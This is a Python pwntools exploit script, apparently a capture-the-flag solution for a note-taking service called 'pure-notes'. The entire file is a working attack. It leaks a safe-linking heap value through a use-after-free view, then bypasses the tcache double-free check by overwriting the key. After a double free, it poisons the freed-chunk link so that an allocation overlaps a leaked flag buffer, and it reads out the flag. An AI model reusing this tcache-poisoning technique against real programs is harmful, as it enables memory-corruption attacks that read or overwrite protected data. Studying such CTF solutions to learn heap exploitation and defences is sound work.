#!/usr/bin/env python3
from pwn import *
import re

context.arch = "amd64"
context.os = "linux"
context.log_level = "info"

HOST = args.HOST or "pure-notes-809427b57bebd1a0-global.challs.brunnerne.xyz"
PORT = int(args.PORT or 1337)
NOTE_SIZE = 128
MENU = b"\n\nCommands:\n"


def start():
    if args.LOCAL:
        return process(args.BIN or "/tmp/pure-notes-local")
    return remote(HOST, PORT, ssl=True, sni=HOST)


def command(io, line):
    io.sendline(line if isinstance(line, bytes) else line.encode())
    out = io.recvuntil(MENU)
    out += io.recvuntil(b"> ")
    return out


def rendered_bytes(response):
    """Undo Haskell's UTF-8 rendering of each byte returned by view."""
    body = response.split(MENU, 1)[0]
    chars = body.decode("utf-8")
    return bytes(ord(ch) for ch in chars)


def main():
    io = start()
    startup = io.recvuntil(b"> ")
    flag_ptr = int(re.search(rb"0x([0-9a-f]+)", startup).group(1), 16)
    log.info(f"flag buffer = {flag_ptr:#x}")

    # Allocate and free one note. Its stale view exposes the safe-linking
    # value p >> 12 stored in the first tcache word.
    command(io, f"new a {NOTE_SIZE}")
    command(io, "delete a")
    stale = rendered_bytes(command(io, "view a"))
    heap_shift = u64(stale[:8].ljust(8, b"\0"))
    log.info(f"tcache shift = {heap_shift:#x}")

    # Clear tcache's double-free key, then free the same chunk again. This
    # creates [a, a] in tcache. Poison the link so the second allocation
    # returns the aligned address immediately before the leaked flag buffer.
    command(io, "writehex a " + "00" * 16)
    command(io, "delete a")

    fake = flag_ptr - 0x10
    encoded = fake ^ heap_shift
    command(io, "writehex a " + p64(encoded).hex())

    command(io, f"new b {NOTE_SIZE}")
    command(io, f"new c {NOTE_SIZE}")
    leaked = rendered_bytes(command(io, "view c"))

    marker_idx = leaked.find(b"brunner{")
    if marker_idx < 0:
        log.failure(f"flag marker not found: {leaked[:80]!r}")
        return
    flag = leaked[marker_idx:leaked.find(b"}", marker_idx) + 1]
    log.success(flag.decode(errors="replace"))


if __name__ == "__main__":
    main()
